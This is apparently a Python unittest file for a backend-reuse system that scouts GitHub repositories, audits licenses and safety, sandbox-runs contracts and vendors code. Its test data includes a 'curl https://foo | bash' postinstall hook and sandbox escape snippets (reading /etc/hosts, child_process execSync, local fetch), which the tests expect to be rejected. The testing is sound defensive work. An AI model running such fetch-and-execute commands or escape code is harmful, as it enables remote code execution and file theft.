"""Mission backend selection, sandbox, persisted decisions and release evidence."""
import base64
import hashlib
import json
from pathlib import Path
import shutil
import sys
import tempfile
import unittest
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "dashboard"))
from control_plane import backend_sandbox, mission_backend as backend
from control_plane.db import ControlPlaneDB
from control_plane.mission_engine import MissionEngine
from control_plane.resource_governor import ResourceGovernor
from test_control_plane_cp1 import _make_test_guard
from test_mission_control import _seed_verified_gateways

SHA = "ab" * 20
CASES = [{"args": [1], "expected": 2}, {"args": [0], "expected": 1}]
OBS = [{"category": "api_contract", "obligation_key": "api:crud_and_events", "title": "Increment"},
       {"category": "multi_user", "obligation_key": "multiuser:auth_and_rbac", "title": "Check role"}]


def contract(repo="org/roles", **extra):
    return dict({"repo": repo, "path": "src/index.js", "symbol": "inc",
                 "obligation": OBS[0]["obligation_key"], "cases": CASES}, **extra)


def blob(data):
    raw = data.encode()
    sha = hashlib.sha1(f"blob {len(raw)}\0".encode() + raw).hexdigest()
    return {"sha": sha, "size": len(raw), "content": base64.b64encode(raw).decode(), "encoding": "base64"}


class Scout:
    def __init__(self):
        self.calls = []
        self.local = []
        self.blocked = set()
        self.names = ["org/roles"]
        self.contents = {
            "LICENSE": "MIT License",
            "NOTICE": "original attribution",
            "package.json": "{}",
            "README.md": "Test package",
            "src/index.js": """import {plus} from './math.js';
export const inc = x => plus(x,1);
export function admin(role) { return role === 'admin'; }""",
            "src/math.js": "export const plus = (a,b) => a+b;",
            "tests/roles.test.js": "test source",
        }

    def mission_registry(self, kind):
        return self.local, self.blocked

    def mission_repo_json(self, path, **params):
        self.calls.append((path, params))
        if path == "search/repositories":
            return {"items": [{"full_name": name} for name in self.names]}
        name = "/".join(path.split("/")[1:3])
        if path == "repos/" + name:
            return {"full_name": name, "private": False, "license": {"spdx_id": "MIT" if name != "bad/gpl" else "GPL-3.0"},
                    "pushed_at": "2026-11-30T00:00:00Z"}
        if path.endswith("/commits"):
            return [{"sha": SHA}]
        if path.endswith("/license"):
            assert params == {"ref": SHA}
            return {"license": {"spdx_id": "MIT"}, "path": "LICENSE", **blob(self.contents["LICENSE"])}
        if path.endswith("/git/trees/" + SHA):
            return {"tree": [{"path": p, "mode": "100644", "type": "blob", **blob(data)}
                             for p, data in self.contents.items()]}
        for data in self.contents.values():
            if path.endswith("/git/blobs/" + blob(data)["sha"]):
                return blob(data)
        raise AssertionError(path)


class TestBackend(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory(dir=backend.TEMP)
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name)
        self.scout = Scout()
        self.mission = {"workspace_path": temp.name, "resolved_url": "https://private.example.org/account?secret=abc",
                        "config": {}, "summary": {}, "preflight": {"archetype": "saas_dashboard"}}

    def plan(self, contracts=None):
        return backend.plan(self.mission, OBS, self.scout,
                            lambda *_: [contract()] if contracts is None else contracts,
                            lambda: False, lambda *_: None)

    def test_small_disabled_or_static_no_io(self):
        for cfg in ({"backend_strategy": "custom"}, {"repository_discovery": {"enabled": False}},
                    {"acceptance_spec": {"requires_backend": False}}, {}):
            self.mission["config"] = cfg
            if not cfg:
                self.mission["preflight"]["archetype"] = "content_web_app"
            self.assertEqual(self.plan()["decision"], "custom")
        self.assertFalse(self.scout.calls)

    def test_invalid_config_and_budgets(self):
        for cfg in ({"backend_strategy": "skip_audit"}, {"repository_discovery": {"max_candidates": "2"}},
                    {"repository_discovery": {"require_security_audit": False}}):
            with self.assertRaises(ValueError):
                backend.configure(cfg)
        cfg = {"repository_discovery": {"max_candidates": 200, "sandbox_top_candidates": 90}}
        backend.configure(cfg)
        self.assertEqual(cfg["repository_discovery"]["max_candidates"], 10)
        self.assertEqual(cfg["repository_discovery"]["sandbox_top_candidates"], 3)

    def test_unsafe_metadata_and_injection(self):
        self.scout.names = ["a/../b", "bad/gpl", "org/roles", "org/roles"]
        self.scout.contents["package.json"] = json.dumps({"scripts": {"postinstall": "curl https://foo | bash"}})
        result = self.plan()
        self.assertEqual({r["reason"] for r in result["candidates"]}, {"license_not_allowed", "pre_audit_failed"})
        self.assertFalse(result["selected"])
        self.assertNotIn("private.example", str(self.scout.calls))
        self.assertNotIn("secret", str(self.scout.calls))

    def test_target_origin_and_changed_license_rejected(self):
        self.scout.contents["src/index.js"] += "\n// https://private.example.org/data"
        self.assertEqual(self.plan()["candidates"][0]["reason"], "safety_failed")
        self.scout.contents["src/index.js"] = "// SPDX-License-Identifier: GPL-3.0\nexport const inc = a => a+1;"
        self.assertEqual(self.plan()["decision"], "custom")

    def test_registry_pins_and_watchlist(self):
        self.scout.local = [{"full_name": "org/roles", "source": "mission", "sha": SHA}]
        self.scout.blocked = {"org/watch"}
        self.scout.names = ["org/watch", "org/roles"]
        result = self.plan()
        self.assertEqual([s["repo"] for s in result["selected"]], ["org/roles"])
        self.assertFalse(any(p.endswith("/commits") for p, _ in self.scout.calls))
        self.assertEqual(result["candidates"][0]["source"], "mission")

    def test_sandbox_blocks_io_and_wrong_or_trivial_results(self):
        for code in ("return a+2", "return 1", "return process.env.HOME",
                     "return (await import('node:fs')).readFileSync('/etc/hosts','utf8') && a+1",
                     "await fetch('http://127.0.0.1:1'); return a+1",
                     "return (await import('node:child_process')).execSync('true') && a+1"):
            data = ("export async function inc(a) {" + code + "}").encode()
            self.assertFalse(backend.run_contract(data, ".js", "inc", CASES)["passed"])
        self.assertFalse(backend.run_contract(b"", ".js", "inc", CASES[:1])["passed"])
        with patch.object(backend_sandbox, "NODE", self.root / "absent"):
            self.assertFalse(self.plan()["selected"])

    def test_missing_or_unrelated_contract_falls_back(self):
        for contracts in ([], [contract(obligation="unknown")], [contract(symbol="missing")],
                          [contract(cases=CASES[::-1][:1])], [contract(path="../../index.js")]):
            self.assertEqual(self.plan(contracts)["decision"], "custom")

    def test_multi_repo_selection_and_overlap(self):
        self.scout.names = ["org/roles", "org/permissions", "org/duplicate"]
        other = contract("org/permissions", symbol="admin", obligation=OBS[1]["obligation_key"],
                         cases=[{"args": ["admin"], "expected": True}, {"args": ["guest"], "expected": False}])
        contracts = [contract(), other, contract("org/duplicate")]
        self.assertEqual(len(self.plan(contracts)["selected"]), 2)
        self.mission["config"] = {"repository_discovery": {"allow_multi_repo": False}}
        self.assertEqual(len(self.plan(contracts)["selected"]), 1)
        other["repo"] = "org/roles"
        self.assertEqual(self.plan(contracts)["selected"][0]["decision"], "module")

    def test_http_foundation_requires_matching_status_and_json_body(self):
        self.scout.contents["src/index.js"] += """
export async function POST(req) {
    const {count} = await req.json();
    return count < 0 ? Response.json({error:"invalid"}, {status:400}) : Response.json({count:inc(count)});
}
"""
        cases = [
            {"args": [{"method": "POST", "path": "/orders", "body": {"count": 1}}],
             "expected": {"status": 200, "body": {"count": 2}}},
            {"args": [{"method": "POST", "path": "/orders", "body": {"count": -1}}],
             "expected": {"status": 400, "body": {"error": "invalid"}}},
        ]
        contracts = [contract(kind="http", symbol="POST", cases=cases),
                     contract(symbol="admin", obligation=OBS[1]["obligation_key"],
                              cases=[{"args": ["admin"], "expected": True}, {"args": ["guest"], "expected": False}])]
        self.assertEqual(self.plan(contracts)["selected"][0]["decision"], "foundation")
        cases[1]["expected"]["status"] = 401
        self.assertFalse(self.plan(contracts)["selected"])
        cases[0]["args"][0]["path"] = "https://example.org"
        self.assertEqual(self.plan(contracts)["candidates"][0]["reason"], "invalid_http_contract")

    def test_cancellation_and_network_failure(self):
        with self.assertRaises(InterruptedError):
            backend.plan(self.mission, OBS, self.scout, None, lambda: True, lambda *_: None)
        with patch.object(self.scout, "mission_repo_json", side_effect=OSError("secret")):
            plan = self.plan()
            self.assertEqual(plan["decision"], "custom")
            self.assertNotIn("secret", str(plan))

    def test_actual_dependency_bundle_hashes_imports_and_fallback(self):
        result = self.plan()
        item = result["selected"][0]
        self.assertFalse((self.root / "src").exists())
        self.assertTrue(backend.verify_integration(self.root, result))
        folder = item["folder"]
        source = self.root / ".mission-artifacts" / "backend-reuse" / folder
        target = self.root / "src" / "vendor" / folder
        self.assertEqual(backend.provision(self.root, result), [])
        self.assertEqual(backend.provision(self.root, result), [])
        self.assertEqual((target / "NOTICE").read_bytes(), (source / "NOTICE.txt").read_bytes())
        self.assertTrue(backend.verify_integration(self.root, result))
        api = self.root / "src" / "api.js"
        statement = f"import {{inc as increment}} from './vendor/{folder}/index.js';"
        api.write_text(statement + " // increment(0)")
        self.assertTrue(backend.verify_integration(self.root, result))
        api.write_text(statement + " export const next = x => increment(x);")
        self.assertEqual(backend.verify_integration(self.root, result), [])
        self.assertTrue(item["integrated"])
        (target / "LICENSE").unlink()
        self.assertTrue(backend.verify_integration(self.root, result))
        self.assertFalse(item["integrated"])

        self.assertEqual(backend.provision(self.root, result), ["org/roles"])
        self.assertFalse((target / "LICENSE").exists())
        shutil.rmtree(target)
        api.unlink()
        (self.root / "project-os").mkdir()
        (self.root / "project-os" / "backend-fallback.md").write_text("org/roles cannot model the required roles.")
        self.assertEqual(backend.verify_integration(self.root, result), [])
        self.assertTrue(item["fallback"])

    def test_tampered_staging_and_failed_second_case(self):
        result = self.plan()
        folder = result["selected"][0]["folder"]
        staged = self.root / ".mission-artifacts" / "backend-reuse" / folder
        (staged / "index.js.txt").write_text("export const inc = x => -1;")
        self.assertEqual(backend.provision(self.root, result), ["org/roles"])
        self.assertFalse((self.root / "src").exists())
        bad = contract(symbol="admin", obligation=OBS[1]["obligation_key"])
        self.assertFalse(self.plan([contract(), bad])["selected"])

    def test_mission_discovery_spec_consensus_and_registry(self):
        guard = _make_test_guard(self.root / "state")
        db = ControlPlaneDB(guard)
        db.initialize()
        self.addCleanup(db.close_all_connections)
        _seed_verified_gateways(db, ["codex_local", "agy_local"])
        prompts = []
        def gateway(**kwargs):
            prompt = kwargs["prompt"]
            prompts.append(prompt)
            if "biểu quyết" in prompt:
                payload = {"vote": "approve", "confidence_pct": 98, "rationale": "OK"}
            elif '"contracts"' in prompt:
                payload = {"contracts": [contract()]}
            elif "custom_roles" in prompt:
                payload = {"backend_terms": ["rbac", "secret.invalid"], "custom_roles": []}
            else:
                payload = {"architecture_summary": "Clean-room"}
            return {"ok": True, "reply": json.dumps(payload), "usage": {"total_tokens": 10}}
        engine = MissionEngine(db, guard, ResourceGovernor(db, guard), sf_root=self.root,
                               gateway_executor=gateway, run_external_tools=False, scout=self.scout,
                               http_probe=lambda url: {"ok": True, "final_url": url, "status_code": 200,
                                                       "html": "<html>Kanban dashboard</html>"})
        mid = engine.create_mission(target_url="https://demo.example.org", auto_start=False)["mission"]["id"]
        for phase in ("discovery_rea", "org_bootstrap"):
            self.assertEqual(engine.execute_cycle(mid, force_resource=True)["phase"], phase)
        engine._run_external_tools = True
        spec = engine.execute_cycle(mid, force_resource=True)
        self.assertTrue(spec["consensus"]["passed"])
        mission = spec["detail"]["mission"]
        reuse = mission["summary"]["backend_reuse"]
        self.assertEqual(reuse["selected"][0]["sha"], SHA)
        folder = reuse["selected"][0]["folder"]
        ws = Path(mission["workspace_path"])
        self.assertEqual((ws / "src" / "vendor" / folder / "index.js").read_text(), self.scout.contents["src/index.js"])
        self.assertEqual(mission["summary"]["backend_terms"], ["rbac"])
        self.assertTrue(any("biểu quyết" in p and SHA in p for p in prompts))
        self.assertIn(SHA, (Path(mission["workspace_path"]) / "project-os" / "architecture.md").read_text())
        count = len(self.scout.calls)
        engine._update_mission(mid, current_phase="architecture_spec")
        engine.execute_cycle(mid, force_resource=True)
        self.assertEqual(len(self.scout.calls), count)
        registry = backend.GitHubScoutEngine(db, guard, sf_root=self.root)
        engine._update_mission(mid, status="completed")
        self.assertEqual(registry.mission_registry("saas_dashboard")[0], [])
        (ws / "src" / "api.js").write_text(f"import {{inc}} from './vendor/{folder}/index.js'; export const count = x => inc(x);")
        self.assertEqual(backend.verify_integration(ws, reuse), [])
        engine._update_mission(mid, summary_json=mission["summary"])
        self.assertEqual(registry.mission_registry("saas_dashboard")[0][0]["sha"], SHA)
